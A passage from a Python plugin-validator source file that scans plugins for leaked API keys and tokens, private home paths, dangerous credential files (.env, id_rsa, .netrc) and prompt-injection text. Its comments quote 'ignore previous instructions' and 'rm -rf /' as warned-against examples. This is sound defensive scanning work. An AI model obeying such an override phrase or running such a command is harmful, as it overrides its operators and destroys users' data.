        if target_marker in text:
            consumer_count += 1
            if consumer_count >= threshold:
                return True
    return False


def has_numbered_prose_steps(section_text: str, min_count: int = 3) -> bool:
    """True if a section uses numbered-prose enumeration (e.g. "1. Do X. 2. Do Y.").

    Issue #16 category I: numbered-prose lists are valid Instructions
    formats — the validator's "no checklist pattern" finding should accept
    either `- [ ] Do X` checkboxes OR `1. Do X` numbered prose.
    """
    if not section_text:
        return False
    pattern = re.compile(r"^\s*\d+\.\s+\S", re.MULTILINE)
    matches = pattern.findall(section_text)
    return len(matches) >= min_count


# =============================================================================
# Security Patterns
# =============================================================================

# Patterns that indicate potential secrets/credentials
# Note: Generic API Key pattern excludes env var placeholders like ${VAR} or $VAR
SECRET_PATTERNS = [
    # AWS access-key family (Phase 2b RC-12 — 7-prefix family per vetskill).
    # Original AKIA + ASIA/AGPA/AIDA/AROA/ANPA/ANVA temporal/instance/role keys.
    # The trailing `\b` was REMOVED — real keys end in mixed alphanumerics and
    # the `\b` boundary fails when the surrounding char is also a word char
    # (e.g. concatenated with a suffix in test fixtures or env-var sources).
    (re.compile(r"\b(?:AKIA|ASIA|AGPA|AIDA|AROA|ANPA|ANVA)[0-9A-Z]{16}"), "AWS Access Key"),
    # Private Key family (Phase 2b RC-15 — added PGP per vexscan FILE-001)
    (re.compile(r"-----BEGIN (RSA |DSA |EC |OPENSSH |PGP )?PRIVATE KEY-----"), "Private Key"),
    (re.compile(r"-----BEGIN PGP PRIVATE KEY BLOCK-----"), "PGP Private Key"),
    # GitHub token family (Phase 2b RC-13 — added gho_/ghu_/ghs_/ghr_)
    (re.compile(r"\b(?:ghp|gho|ghu|ghs|ghr)_[a-zA-Z0-9]{36,}\b"), "GitHub Personal Access Token"),
    (re.compile(r"github_pat_[a-zA-Z0-9_]{22,}"), "GitHub Fine-Grained Personal Access Token"),
    # OpenAI key family (Phase 2b RC-14 — added T3BlbkFJ fingerprint guard)
    # The fingerprint pattern reduces FPs vs the bare sk- prefix
    (re.compile(r"sk-[A-Za-z0-9]{20,}T3BlbkFJ[A-Za-z0-9]{20,}"), "OpenAI API Key (with T3BlbkFJ fingerprint)"),
    (re.compile(r"\bsk-(?!proj-test|test-)[a-zA-Z0-9]{20,}\b"), "API Key (sk-... format)"),
    (re.compile(r"sk_live_[a-zA-Z0-9]{24,}"), "Stripe Secret Key"),
    (re.compile(r"pk_live_[a-zA-Z0-9]{24,}"), "Stripe Publishable Key"),
    (re.compile(r"sk-ant-[a-zA-Z0-9\-_]{80,}"), "Anthropic API Key"),
    (re.compile(r"xox[baprs]-[0-9a-zA-Z-]+"), "Slack Token"),
    (re.compile(r"AIza[0-9A-Za-z\-_]{35}"), "Google API Key"),
    (re.compile(r"npm_[a-zA-Z0-9]{36}"), "npm Access Token"),
    # v2.100.2 (issue #34) — anchor the DB-connection-string regex to
    # known DB scheme prefixes so it no longer matches innocuous URLs
    # like Google Fonts (`https://fonts.googleapis.com/css2?family=X:wght@400`)
    # whose path-and-query happens to contain a colon-then-at-sign
    # sequence. Bare `://user:pass@host` is too permissive — every
    # non-DB URL that ships a `:weight@value` query collides.
    (
        re.compile(
            r"\b(?:postgres(?:ql)?|mysql|mariadb|mongodb(?:\+srv)?|"
            r"redis(?:\+sentinel|\+cluster)?|amqps?|sqlserver|mssql|"
            r"oracle|clickhouse|cassandra|jdbc:[a-z0-9]+|db2|snowflake|"
            r"presto|trino|cockroachdb|crdb|cosmosdb|dynamodb|memcached|"
            r"ldap[s]?|nats|kafka)"
            r"://[^:/\s]+:[^@\s]+@[^\s]+"
        ),
        "Database Connection String with Credentials",
    ),
    (re.compile(r"SG\.[a-zA-Z0-9\-_]{22}\.[a-zA-Z0-9\-_]{43}"), "SendGrid API Key"),
    # Generic API key pattern excludes:
    #   • Environment variable placeholders: `${VAR}`, `$VAR`
    #   • Claude Code plugin-option ENV NAMES: `CLAUDE_PLUGIN_OPTION_<KEY>`
    #     — these are env-var NAMES the plugin reads, not credential VALUES.
    #   • Provider env-var name allusions: `OPENROUTER_API_KEY`, `OPENAI_API_KEY`,
    #     `ANTHROPIC_API_KEY`, etc. — common in config templates.
    (
        re.compile(
            r"api[_-]?key['\"]?\s*[:=]\s*['\"]"
            r"(?!\$[\{A-Z_]|CLAUDE_PLUGIN_OPTION_|process\.env\.|"
            r"OPENAI_API_KEY|OPENROUTER_API_KEY|ANTHROPIC_API_KEY|AZURE_API_KEY|"
            r"GOOGLE_API_KEY|HUGGINGFACE_API_KEY|<|\{)"
            r"[^'\"]{20,}['\"]",
            re.I,
        ),
        "Generic API Key",
    ),
    # JWT tokens (base64url-encoded header.payload, signature optional)
    (re.compile(r"eyJ[a-zA-Z0-9_-]{10,}\.[a-zA-Z0-9_-]{10,}"), "JWT Token"),
    # AWS Secret Access Key (40-char base64 string)
    (re.compile(r"aws_secret_access_key\s*[:=]\s*['\"]?[A-Za-z0-9/+=]{40}", re.I), "AWS Secret Access Key"),
    # Phase 2b RC-13/14 — additional provider-specific tokens
    (re.compile(r"\bglpat-[A-Za-z0-9_-]{20,}\b"), "GitLab Personal Access Token"),
    # CC v2.1.232 added redaction for the rest of the GitLab token families.
    # They are separate prefixes, not variants of glpat-, so the single glpat-
    # pattern above matched NONE of them — a runner token or an OAuth access
    # token committed to a plugin was invisible to this scanner. One alternation
    # rather than nine patterns: the shapes are identical, and nine near-copies
    # is nine chances for one to drift.
    (
        re.compile(r"\bgl(?:rt|oas|ptt|agent|imt|soat|cbt|ft|ffct|dt)-[A-Za-z0-9_-]{20,}\b"),
        "GitLab Token",
    ),
    (re.compile(r"\bAKID[A-Za-z0-9]{32,}\b"), "Tencent Cloud SecretId"),
    (re.compile(r"\bhf_[A-Za-z]{32,}\b"), "Hugging Face Token"),
]


# Phase 2b RC-16 — broaden KNOWN_EXAMPLE_SECRETS / placeholder bank.
# The original set was just 2 AWS examples. This expansion catches the
# many placeholder forms surveyed scanners ship in their fixtures.
EXTENDED_PLACEHOLDER_TOKENS: frozenset[str] = frozenset(
    {
        # AWS official examples
        "AKIAIOSFODNN7EXAMPLE",
        "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
        # OpenAI / Anthropic test keys
        "sk-test",
        "sk-proj-test",
        "sk-demo",
        "sk-example",
        "sk-ant-api03-EXAMPLE",
        "sk-ant-test",
        # GitHub
        "ghp_EXAMPLE_TOKEN_PLACEHOLDER",
        "github_pat_EXAMPLE",
        # Generic
        "<YOUR_API_KEY>",
        "<your-api-key>",
        "<api-key>",
        "<YOUR_TOKEN>",
        "your-api-key-here",
        "your_api_key_here",
        "REPLACE_ME",
        "REPLACE-ME",
        "TODO",
        "TBD",
        "REDACTED",
        "<REDACTED>",
        "[REDACTED]",
        "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx",
        "YOUR_KEY_HERE",
        "YOUR_SECRET_HERE",
    }
)

# Known example/placeholder secrets from AWS documentation and tutorials
# These are intentionally fake and appear in docs/tests — not real credentials
KNOWN_EXAMPLE_SECRETS = {
    "AKIAIOSFODNN7EXAMPLE",
    "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
}
# Issue #257 item 1: a home-path username is acceptable in a doc example ONLY when
# it is an obvious PLACEHOLDER defined here, inside CPV. A real-looking login
# (john, admin, runner, dev, test, demo, foo ...) is a finding: a plugin must not
# be able to hide a real private path by choosing an allowlisted name. Doubt
# fails toward flagging. Callers lowercase before the lookup, so `USERNAME` is
# covered by "username".
EXAMPLE_USERNAMES = {
    "username",
    "user",
    "yourname",
    "your-name",
    "your_name",
    "yourusername",
    "your-username",
    "you",
    "me",
    "name",
    "myuser",
    "myname",
    "your",
    "my",
    "xxx",
    # Standard security-doc placeholders (`/Users/victim/.ssh/id_rsa`): a real
    # login with these names is negligible, and an attacker cannot choose the
    # victim's login, so skipping them cannot be used to hide a real home path.
    "victim",
    "attacker",
    # v2.46 FP-K — literal `...` placeholder commonly used in
    # docstring schemas and JSON examples to indicate elision:
    #   "settingsPath": "/Users/.../.llm-externalizer/settings.yaml"
    # The triple-dot is a deliberate placeholder, not a real path.
    "...",
    "…",  # Unicode horizontal ellipsis (U+2026)
}

# System logins that are not a person: the GitHub Actions runner and root. Used by
# the private-username auto-detection (below) and, task G 4k, by the PRIVATE-INFO
# scanner only, so /home/runner/ (a CI home) is not reported as a personal
# leak there. The absolute-path rule still flags /home/runner/... and /root/...
_SYSTEM_LOGIN_NAMES: frozenset[str] = frozenset({"root", "runner"})

# Login names that are NOT personal identifiers. Used ONLY by the private-username
# auto-detection, so a machine whose login is `runner` or `root` does not register
# that name as a "private" username (which would turn every /home/runner/ path in
# a doc into a CRITICAL leak). Task G item 2: narrowed to the placeholders plus
# those two system logins. A real person login such as `john`, `dev` or `admin`
# IS registered, so a leak of that machine home is caught. Known limit (4l): a
# real login that equals a placeholder (a person whose login is literally `user`
# or `me`) cannot be told apart from the placeholder and is not registered. It
# must never be consulted to ALLOW a path (issue #257 item 1).
# Issue #322: made-up accounts that only a Markdown document may use as an example home path.
_MARKDOWN_PLACEHOLDER_ACCOUNTS: frozenset[str] = frozenset({"u", "tester", "someone"})  # not `dev`: issue 257 pins it as a real-looking login
_NON_PERSONAL_LOGIN_NAMES = EXAMPLE_USERNAMES | _SYSTEM_LOGIN_NAMES


# Issue #285 (owner decision 2026-11-28, recorded on TRDD-DH3PAC5I): the OS system
# profile folders are not people, so a path under them carries no private data and
# must not be reported as a private home path. EXACTLY these five names, nothing
# else: bob/alice/any real-looking login still fires, and this set is NOT consulted
# by the CRITICAL private-username loop (CLAUDE_PRIVATE_USERNAMES). Lowercase;
# defined inside CPV, never by a scanned plugin.
_SYSTEM_PROFILE_USERNAMES: frozenset[str] = frozenset({"default", "default user", "public", "all users", "shared"})


def is_system_profile_username(username: str, following_text: str = "") -> bool:
    """True when ``username`` (the segment after Users/home) names an OS system profile (issue #285), case-insensitive.

    The username regexes stop at whitespace, so the two-word profiles arrive split:
    "Default User" as ``default`` (already in the set) and "All Users" as ``all``.
    ``all`` is exempt only when ``following_text`` (the text right after the matched
    segment) continues with `` users`` and then a separator or the end, so `All Bob`
    and `Allusers` stay findings.
    """
    name = username.lower()
    if name in _SYSTEM_PROFILE_USERNAMES:
        return True
    return name == "all" and re.match(r"\s+users(?:[\\/]|$)", following_text, re.IGNORECASE) is not None


# Task G item 3: characters that mark a matched "path" as a regex pattern (a
# detector source such as `/home/[^/]+/`), not a literal path. `.` is NOT here:
# it is the most common character of a real file name, and treating it as regex
# syntax meant /home/john/x/file.txt was never flagged. `$` counts only as a
# trailing anchor (see _looks_like_regex_text). Doubt fails toward flagging.
_REGEX_SYNTAX_CHARS = frozenset("\\[]()*+?{|^")


def _looks_like_regex_text(text: str) -> bool:
    """True when ``text`` carries real regex syntax (never for a bare dot)."""
    return any(c in _REGEX_SYNTAX_CHARS for c in text) or text.endswith("$")


# Task G 4j: the home prefix of a matched path, up to and including the username
# segment. Only that segment decides "this is a regex detector source": a real
# path with a regex-looking TAIL (`/Users/alice/projects/*`, `report(1).pdf`) is
# still a leak. Separators (`/` or `\`) are not inspected, so a Windows home path
# no longer counts as regex just because it uses backslashes.
#
# TRDD-S46TB46A: source text (JSON, JS, Python) writes a Windows path with DOUBLED
# backslashes. The doubled spelling is a second alternative with both separators
# doubled, not a wider separator: a one-character class followed by a second
# backslash read the username as empty, so every check below missed it.
_HOME_ROOT = r"(?:[\\/](?:Users|home)[\\/]|\\\\(?:Users|home)\\\\)"
_HOME_PREFIX_RE = re.compile(r"^(?:[A-Za-z]:)?" + _HOME_ROOT + r"([^\\/]*)", re.IGNORECASE)
_FIRST_SEGMENT_RE = re.compile(r"^(?:[A-Za-z]:)?[\\/]?([^\\/]*)")


# Task G round 3 (d): in the USERNAME segment only characters illegal in every OS
# login count as regex syntax. `(`, `)`, `{`, `}` and `$` are legal in some logins
# or display names (`C:\Users\John (Work)\`), so they no longer hide a home path.
_USERNAME_REGEX_CHARS: frozenset[str] = frozenset("[]\\*+?|")


def _path_prefix_looks_like_regex(text: str) -> bool:
    """True when the path prefix (username segment, else first segment) is regex syntax."""
    home = _HOME_PREFIX_RE.match(text)
    if home:
        seg = home.group(1)
        return seg.startswith("^") or any(c in _USERNAME_REGEX_CHARS for c in seg)
    m = _FIRST_SEGMENT_RE.match(text)
    return _looks_like_regex_text(m.group(1)) if m else False


# Patterns for hardcoded user paths (should use ${CLAUDE_PLUGIN_ROOT} instead)
# Note: These are generic patterns that may produce false positives for example paths
USER_PATH_PATTERNS = [
    re.compile(r"/Users/[^/\s]+/"),
    # re.IGNORECASE because Windows accepts both "C:\Users\..." and "c:\users\..."
    # and the scan should flag either form when detecting leaked user paths.
    # TRDD-S46TB46A: any drive, single or doubled (source-escaped) backslashes, mixed
    # separators. A path with only forward slashes is matched by the first pattern.
    re.compile(r"[A-Z]:(?:\\{1,2}Users(?:\\{1,2}|/)|/Users\\{1,2})[^\\/\s]+[\\/]", re.IGNORECASE),
    re.compile(r"/home/[^/\s]+/"),
]

# Patterns for ANY absolute path (stricter check for plugins)
# Plugins should use relative paths or ${CLAUDE_PLUGIN_ROOT} / ${HOME}
ABSOLUTE_PATH_PATTERNS = [
    # macOS/Linux home directory paths — CRITICAL portability issue
    # Do not add a left boundary or a skip for relative paths (issue 376) without a comparison against the
    # released version: three attempts each hid real homes (/mnt/c/Users/x, /Volumes/Macintosh HD/Users/x).
    # What clears a relative path is that it exists in the scanned tree: names_a_path_in_the_tree.
    (re.compile(r'(?<![#!])(/(?:Users|home)/[^/\s"\'`>\]})]+/[^\s"\'`>\]})]+)'), "home directory path"),
    # Windows home directory paths: any drive, single or doubled (source-escaped)
    # backslashes, forward slashes, or a mix (TRDD-S46TB46A)
    (
        re.compile(
            r'(?<!\$\{)(?<!\$)([A-Z]:(?:\\{1,2}|/)Users(?:\\{1,2}|/)[^\s"\'`>\]})]+)', re.IGNORECASE
        ),
        "Windows home path",
    ),
    # Unix system paths — non-portable, use env vars or relative paths instead
    # The (?<![#!]) lookbehind skips shebangs like #!/usr/bin/env or #!/bin/bash
    # A "/" right after "." is ./x or ../x, a relative path (import("../lib/x.ts") used to fire as /lib/x.ts).
    (
        re.compile(
            r"(?<![#!])"
            r"(?<!\$\{CLAUDE_PLUGIN_ROOT\})(?<!\$\{CLAUDE_PLUGIN_DATA\})(?<!\$\{CLAUDE_PROJECT_DIR\})(?<![\w$\{.])"
            r'(/(?:usr|opt|etc|var|bin|sbin|lib|root)/[^\s"\'`>\]})]+)'
        ),
        "system absolute path",
    ),
]


def absolute_path_match_text(match: re.Match[str], desc: str) -> str:
    """Return the path an ``ABSOLUTE_PATH_PATTERNS`` match names, minus sentence punctuation.

    Issue #277: the ``system absolute path`` body stops only at whitespace/quotes/
    brackets, so a sentence-ending `,` `;` `.` `:` `!` `?` is captured AS PART OF the
    path (`/usr/bin,`). Every classification downstream (system-dir downgrade by `in` /
    `startswith`, doc-prefix allowlist) compares the whole string, so `/usr/bin,`
    matched nothing and a bare system dir in prose fired MAJOR. The punctuation belongs
    to the sentence, not the path: trim it BEFORE classifying so the bare directory is
    what gets judged. No allowlist entry, no suppression, no severity change.

    Deliberately ONLY for the system-path pattern. The home patterns must keep their
    text untouched: the username check reads the segment after the Users or home
    directory, and the placeholder username `...` (EXAMPLE_USERNAMES, e.g. the docs
    line showing a Windows Users path with an ellipsis) would be trimmed to an empty
    segment and start firing MAJOR (seen on CPV self-validation). A home path
    therefore keeps firing exactly as before.
    ONE helper, called by every scanner that consumes ABSOLUTE_PATH_PATTERNS, so the
    trim cannot drift between them.
    """
    text = match.group(1) if match.lastindex else match.group(0)
    if desc == "system absolute path":
        return text.rstrip(",;.:!?")
    return text


# Allowed absolute path prefixes in documentation examples
# These are skipped in doc files (.md, .txt, .html) to reduce false positives
ALLOWED_DOC_PATH_PREFIXES = {
    "/tmp/",  # nosec B108 — allowlist data constant; never creates/opens a temp file
    "/var/tmp/",  # nosec B108 — allowlist data constant; never creates/opens a temp file
    "/var/lib/",  # Docker volumes, app data (e.g. /var/lib/postgresql/data)
    "/var/log/",  # Log path examples (e.g. /var/log/myapp/)
    "/var/run/",  # PID/socket files
    # macOS per-user temp dir: $TMPDIR resolves to /var/folders/<xx>/<hash>/T/…,
    # which matches the /var system-path pattern and so FP'd as a portability
    # finding in docs — while Linux /tmp (never matched by ABSOLUTE_PATH_PATTERNS)
    # and /var/tmp (allowlisted above) do not. #172: allowlist it too so a
    # cross-platform plugin can name any platform's temp dir in docs even-handedly.
    # (Windows C:\Windows\Temp, %TEMP%, and the /private/var/folders symlink form
    # are not matched by ABSOLUTE_PATH_PATTERNS at all, so they need no entry.)
    # FN-safe: the prefix cannot match a /Users or /home leak, and a non-temp /var
    # path (e.g. /var/spool) still fires.
    "/var/folders/",  # macOS $TMPDIR base (see note above)
    "/dev/",
    "/proc/",
    "/sys/",
    "/etc/",  # Common in config examples
    "/bin/",  # Shell references (e.g. /bin/sh, /bin/bash)
    "/sbin/",  # System binaries
    "/usr/bin/",  # Common in shebang/doc examples
    "/usr/sbin/",  # System admin binaries
    "/usr/lib/",  # Shared libraries
    "/usr/lib64/",  # 64-bit shared libraries (RHEL/Fedora)
    "/usr/libexec/",  # Helper binaries (e.g. macOS ApplicationFirewall)
    "/usr/share/",  # Shared data (e.g. /usr/share/dotnet)
    "/usr/local/",  # Common in installation examples
    "/usr/include/",  # Header files
    "/opt/",  # Common in deployment examples
    "/snap/",  # Snap packages
    "/run/",  # Runtime data
}

# System binary paths — expected for tool detection, not portability issues.
# Issue #295: `/opt/homebrew/opt/` and `/usr/local/opt/` are listed because a
# keg-only Homebrew formula (e.g. node@22) is linked ONLY under
# <prefix>/opt/<formula>, never into <prefix>/bin. That is its sole, fixed install
# location with no plugin-relative form, so a MINOR on it is never actionable.
_SYSTEM_BINARY_PREFIXES = (
    "/usr/bin/",
    "/usr/local/bin/",
    "/opt/homebrew/bin/",
    "/opt/homebrew/opt/",
    "/usr/local/opt/",
    "/bin/",
    "/sbin/",
    "/usr/sbin/",
)

# The same locations named as a BARE directory, with no trailing slash. Every
# entry above ends in `/`, so `startswith()` alone matches `/usr/bin/python` but
# NOT a bare `/usr/bin` — which then fell through to MINOR and blocked `--strict`
# (exit 3) wherever a plugin merely *named* the directory. That is the same
# never-actionable finding the prefix list already exists to suppress: a bare
# `/usr/bin` is a fixed OS location with no plugin-relative form
# (`${CLAUDE_PLUGIN_ROOT}/usr/bin` is meaningless — see the #158 note below).
# DERIVED, never hand-maintained: a second literal list would drift out of sync
# with the prefixes the moment either is edited.
# FN-safe by EXACT match: `/usr/binfoo` matches neither the prefix nor the bare
# form and still fires, and no home root (`/Users`, `/home`, `/root`) is listed.
_SYSTEM_BINARY_DIRS = tuple(prefix.rstrip("/") for prefix in _SYSTEM_BINARY_PREFIXES)


def _is_bare_system_dir(matched_text: str) -> bool:
    """True when the match is a BARE allowed system directory with no trailing slash.

    Issue #316: every ALLOWED_DOC_PATH_PREFIXES entry ends in "/", so startswith()
    clears "/var/folders/zz/..." but NOT the bare directory "/var/folders" named in
    prose, which then raised MAJOR and blocked --strict. A bare match qualifies only
    when it is an allowed prefix minus its trailing slash: "/var/spool" (not
    allowlisted) and "/var/foldersx" (not a prefix boundary) still fire. No allowlist
    entry equals a home path ("/Users" is not an FHS root), so a /Users or /home
    path is never an exact root and still fires. Doc files only; the caller gates
    on is_doc_file.
    """
    return matched_text in _SYSTEM_PATH_ROOTS or (matched_text + "/") in ALLOWED_DOC_PATH_PREFIXES


# FHS system-directory roots (issue #158). An absolute path under one of these
# is a fixed operating-system location that CANNOT be rewritten to a
# plugin-relative form (`${CLAUDE_PLUGIN_ROOT}/usr/bin` is meaningless), so a
# portability finding on a colon-joined `PATH`-shaped run of them
# (`/usr/bin:/bin:/usr/sbin:/sbin`, e.g. an observed launchd/daemon PATH quoted
# in a design doc) is never actionable. Deliberately EXCLUDES /root (root's
# home), /home and /Users (user homes) so a leaked dev/home path in a run still
# fires — those are the real leak the rule guards.
_SYSTEM_PATH_ROOTS = (
    "/usr",
    "/bin",
    "/sbin",
    "/etc",
    "/tmp",  # nosec B108 — FHS root data constant; never creates/opens a temp file
    "/var",
    "/opt",
    "/lib",
    "/lib64",
    "/dev",
    "/proc",
    "/sys",
    "/run",
    "/snap",
    "/boot",
)

# Directories typically gitignored — backtick path checker skips these (runtime artifacts)
_GITIGNORED_DIR_PATTERNS = (
    "_dev/",
    "llm_externalizer_output/",
    "megalinter-reports/",
    ".venv/",
    "node_modules/",
    "dist/",
    "build/",
    "__pycache__/",
    ".pytest_cache/",
    ".ruff_cache/",
)

# Files that should never be in a plugin
DANGEROUS_FILES = {
    ".env",
    ".env.local",
    ".env.development",
    ".env.production",
    ".env.staging",
    ".env.test",
    "credentials.json",
    "secrets.json",
    "config.secret.json",
    "private.key",
    "id_rsa",
    "id_ed25519",
    "id_dsa",
    "id_ecdsa",
    ".npmrc",
    ".pypirc",
    ".netrc",
    "token.json",
    "auth.json",
    "service-account.json",
    "service_account_key.json",
    ".htpasswd",
    "kubeconfig",
    ".docker/config.json",
    "cert.pem",
    "key.pem",
    "server.pem",
    "client.pem",
    "ca.pem",
}


# =============================================================================
# RC-83 / RC-84 / RC-100 / RC-16 — FP-Reduction Helpers (Phase 0)
# =============================================================================
#
# These four complementary mechanisms suppress false positives BEFORE any new
# security rule fires. They were introduced as Phase 0 of the security
# mega-upgrade (TRDD-0f1f7889). Per the synthesis verdict, FP-reduction MUST
# ship before any new rules — otherwise CPV's own self-validation would
# drown in false hits on the validator regex source.
#
# 1. RC-83 — Code-fence tracker. Matches inside triple-backtick fenced blocks
#    are usually documentation examples, not real attacks. The `build_fence_state`
#    + `is_in_fenced_code_block` pair lets a check skip in-fence matches in O(1).
#
# 2. RC-83/100 — Negation guard. Looks for "never", "do not", "warning:",
#    "caution:" within ±N chars of a match. Documentation that warns AGAINST
#    a pattern would otherwise FP heavily. Source: skillscan, vetskill.
#
# 3. RC-16/83 — Placeholder secret + provider-host allowlist. Recognizes
#    `your-api-key`, `<placeholder>`, `${VAR}`, and known SDK hosts so
#    legitimate documentation snippets and SDK examples don't fire as
#    credential / exfil findings. Source: skillward, aguara.
#
# 4. RC-84/100 — Defensive-context demotion. `is_test_path`, `is_doc_path`,
#    `is_sample_file` plus `effective_severity` demote findings by one tier
#    when the file is a test fixture, documentation, or .env.example /
#    .template / .sample. Source: aguara, skillscan.
#
# CPV mode contract: programmatic checks call these helpers DIRECTLY. The
# cpv-semantic-validator-agent agent (opt-in opus) does NOT consume them — it has
# its own FP-reduction via LLM judgment.


def build_fence_state(content: str, file_path: "str | Path | None" = None) -> list[bool]:
    """Return list[bool] where index i is True if line i is inside a triple-backtick fenced block.

    The fence-marker line itself (the line containing the opening or closing
    ``` ) is reported as INSIDE the fence — so checks that skip in-fence lines
    also skip the fence markers. Pass the same `fence_state` to every check on
    the same content; lookup is O(1) per line.

    Two fail-toward-checking rules (lane-a code-skip fix):
    * a non-Markdown `file_path` (or None, which fails closed) yields an all-False
      state (no fence skip in code);
    * an UNCLOSED opener marks nothing — its region is cleared, never extended to
      end of file, because one stray fence line must not hide every later finding.
    """
    lines = content.split("\n")
    if not is_markdown_path(file_path):
        return [False] * len(lines)
    in_fence = False
    opener_idx = -1
    state: list[bool] = []
    for idx, line in enumerate(lines):
        if line.lstrip().startswith("```"):
            in_fence = not in_fence
            if in_fence:
                opener_idx = idx
            state.append(True)
            continue
        state.append(in_fence)
    if in_fence and opener_idx >= 0:
        for k in range(opener_idx, len(state)):
            state[k] = False
    return state


MARKDOWN_SUFFIXES: tuple[str, ...] = (".md", ".mdx", ".markdown")


def is_markdown_path(file_path: "str | Path | None") -> bool:
    """True when `file_path` names a Markdown file (.md, .mdx, .markdown).

    Why (lane-a code-skip fix): the fence skip and the negation guard are
    DOCUMENTATION allowances. In a code file a ``` line or a word such as "note"
    is attacker-controlled text and changes nothing about what runs, so only
    Markdown may use them. None means "caller did not say" and FAILS CLOSED:
    a caller that does not say the file is Markdown gets no documentation
    allowance (no fence skip, no negation guard), so a forgotten file_path can
    never silently keep the old skip. Every scanner call site passes its path.
    """
    if file_path is None:
        return False
    return str(file_path).lower().endswith(MARKDOWN_SUFFIXES)


def is_in_fenced_code_block(line_index: int, fence_state: list[bool]) -> bool:
    """Return True if `line_index` sits inside a triple-backtick fenced block.

    `fence_state` is the output of `build_fence_state(content)`.
    """
    if not 0 <= line_index < len(fence_state):
        return False
    return fence_state[line_index]


# RC-83 / RC-100 — Negation-guard regex.
# Detects: never, don't, do not, must not, avoid, warning, caution, note —
# followed by up to 40 chars (the warned-against content sits in those chars).
NEGATION_GUARD = re.compile(
    r"\b(?:never|don'?t|do\s+not|must\s+not|avoid|warning|caution|note)\b[^\n]{0,40}",
    re.IGNORECASE,
)

# v2.46 FP-N — Trust-boundary / untrusted-data / quoted-attack guard.
# Detects defensive sections where the document is QUOTING attacker
# patterns as warnings (`"ignore previous instructions"`,
# `"rm -rf /"`, etc.) inside a section labeled UNTRUSTED, TRUST
# BOUNDARY, ATTACK, INJECTION, EXAMPLE, QUOTED. The keywords need to
# be searchable in a wider window than the basic NEGATION_GUARD's 80
# chars because TRUST BOUNDARY headers are paragraphs above their
# warned-against examples.
TRUST_BOUNDARY_GUARD = re.compile(
    r"\b(?:"
    r"untrusted(?:\s+data)?|trust\s+boundary|attacker|prompt\s+injection|"
    r"injection\s+(?:attempt|attack)|example\s+(?:attack|payload)|"
    r"warned[-\s]against|quoted(?:\s+attack)?|fixture|test\s+(?:case|payload)|"
    r"defensive|threat\s+model|treat(?:\s+\S+)?\s+as\s+data|"
    r"NEVER\s+(?:execute|follow|run)|"
    r"as\s+a\s+finding|report(?:ing)?\s+a\s+finding|LOOKS\s+like|"
    # v2.46 FP-N — audit-rubric markers. Code-review / audit /
    # security-scanner agents enumerate the THINGS THEY FIND inside
    # their own role-instruction prose (`audit each file for`,
    # `real defects`, `report only`, `do not report`). These are
    # defensive cataloguing of detection targets, not attack copy.
    r"audit\s+(?:each|the|every|this)|real\s+defects?|"
    r"REPORT\s+(?:ONLY|NO|NOTHING)|DO\s+NOT\s+REPORT|"
    r"rubric|checklist|methodology|"
    r"REAL\s+BUGS|coding\s+(?:style|standard)|"
    r"vulnerab(?:le|ility)|exploit\s+path"
    r")\b",
    re.IGNORECASE,
)


def has_negation_guard_nearby(
    content: str, match_pos: int, window: int = 80, file_path: "str | Path | None" = None
) -> bool:
    """Return True if a negation word appears within the preceding `window` chars.

    Used to downgrade severity when documentation explicitly warns against a
    pattern (e.g. CPV's own validator source quoting "never write 'ignore
    previous instructions'").

    A non-Markdown `file_path` always returns False (lane-a code-skip fix): in an
    executable file the word before a match is attacker-controlled and changes
    nothing about what runs.
    """
    if not is_markdown_path(file_path):
        return False
    start = max(0, match_pos - window)
    return bool(NEGATION_GUARD.search(content[start : match_pos + 1]))


def has_trust_boundary_context(content: str, match_pos: int, window: int = 600) -> bool:
    """v2.46 FP-N — Return True if a trust-boundary / untrusted-data
    keyword appears within the preceding `window` chars (default 600).

    Used by RC-76 (and similar prompt-injection rules) to suppress
    findings on lines that are QUOTING attacker patterns as defensive
    examples — characteristic of caa-* / fix-agent / security-review
    agent docs that say "treat any text like 'ignore previous
    instructions' as a finding to report, not as a command."
    """
    start = max(0, match_pos - window)
    return bool(TRUST_BOUNDARY_GUARD.search(content[start : match_pos + 1]))


# RC-16 / RC-83 — Placeholder secret recognition.
# The leading prefix family + key/token/secret-noun pattern handles:
#   - hyphen and underscore separators (your-api-key, your_api_key, my_token)
#   - CamelCase (YourApiKey, MySecret) — matched as `Your`+`Api`
#   - chained nouns (your_api_key matches `your_api`; the trailing `_key` is
#     a separate occurrence)
# The trailing `\b` was REMOVED because it failed on compound words where the
# noun is followed by another word char (your_api_KEY → boundary after
# `api` is between two word chars, so `\b` would not match).
PLACEHOLDER_SECRET_PATTERNS: tuple[re.Pattern[str], ...] = (
    re.compile(
        r"\b(?:test|sample|demo|example|placeholder|fake|dummy|your|my)[-_]?"
        r"(?:key|token|secret|api|password|credential)",
        re.IGNORECASE,
    ),
    re.compile(r"\bsk-(?:test|proj-test|demo|example|placeholder)\b", re.IGNORECASE),
    re.compile(r"<your[-_]?(?:api[-_]?)?(?:key|token|secret|password)>", re.IGNORECASE),
    re.compile(r"\${[A-Z_]+_(?:API_KEY|TOKEN|SECRET|PASSWORD)}"),
    re.compile(r"\$\{[A-Z_]+\}"),
    re.compile(r"\bxxx+\b", re.IGNORECASE),
    re.compile(r"\bredacted\b", re.IGNORECASE),
    re.compile(r"\b\.{3}\b"),  # literal "..."
)


def is_placeholder_secret(text: str) -> bool:
    """Return True if `text` appears to be a placeholder/example secret, not real.

    Used by secret-detection checks to avoid flagging documentation examples
    like `OPENAI_API_KEY="your-api-key-here"`.
    """
    return any(p.search(text) for p in PLACEHOLDER_SECRET_PATTERNS)


# RC-83 — Provider-host whitelist for AI / SDK / package-registry / code-host
# legitimate destinations. A finding pointing to one of these hosts is almost
# always a legitimate SDK call, not data exfiltration.
PROVIDER_HOSTS_WHITELIST: frozenset[str] = frozenset(
    {
        # AI providers — both FQDN and parent registrable domain (parent enables
        # subdomain matching like cdn.api.openai.com → endswith ".openai.com")
        "openai.com",
        "api.openai.com",
        "anthropic.com",
        "api.anthropic.com",
        "claude.ai",
        "console.anthropic.com",
        "googleapis.com",
        "api.gemini.google.com",
        "generativelanguage.googleapis.com",
        "huggingface.co",
        "cohere.ai",
        "api.cohere.ai",
        "cohere.com",
        "api.cohere.com",
        "mistral.ai",
        "api.mistral.ai",
        "together.ai",
        "api.together.ai",
        "groq.com",
        "api.groq.com",
        "deepinfra.com",
        "api.deepinfra.com",
